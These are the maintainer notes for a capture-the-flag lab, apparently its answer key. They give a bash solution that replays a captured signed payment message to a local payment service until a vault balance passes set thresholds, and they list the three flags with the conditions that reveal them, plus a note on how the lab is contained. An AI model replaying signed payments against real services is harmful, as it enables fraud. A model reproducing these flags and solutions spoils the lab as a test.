# Maintainer notes

## Solution

``` bash
m=$(curl -s http://127.0.0.1:8080/provider/last)
body=$(echo "$m" | node -e 'let s="";process.stdin.on("data",d=>s+=d).on("end",()=>process.stdout.write(JSON.parse(s).body))')
sig=$(echo "$m" | node -e 'let s="";process.stdin.on("data",d=>s+=d).on("end",()=>process.stdout.write(JSON.parse(s).signature))')
curl -s -X POST -H "payment-signature: $sig" -d "$body" http://127.0.0.1:8080/payments
for i in $(seq 1 10); do curl -s -X POST -H "payment-signature: $sig" -d "$body" http://127.0.0.1:8080/payments >/dev/null; done
curl -s -H 'Authorization: Bearer lena' http://127.0.0.1:8080/vault
curl -s -H 'Authorization: Bearer lena' http://127.0.0.1:8080/vault/reserve
```

-   `replay-note`: `HACKIN{197e2b8ad0ec5bbda3b4625eb31e0030}` in the answer to a message that is accepted again.
-   `vault-balance`: `HACKIN{ce5de1630c744f377fa4bfee6cdd724a}` in `/vault`, once the balance is at least 100.
-   `reserve-balance`: `HACKIN{043c634dd19ea5202612a1514b45500e}` in `/vault/reserve`, once the balance is at least 500.

The message's signature is valid, and the service keeps no record of the ids it credited.

## Security note

The secret and tags are made up. The provider's secret is in the lab's code,
which is readable from the terminal, so a player may also sign messages. The
service listens on 127.0.0.1 in the container, with a read-only root filesystem,
no capabilities, and no network route. The defensive partner for this weakness is
`advanced-nodejs-distrustful-service-001`.
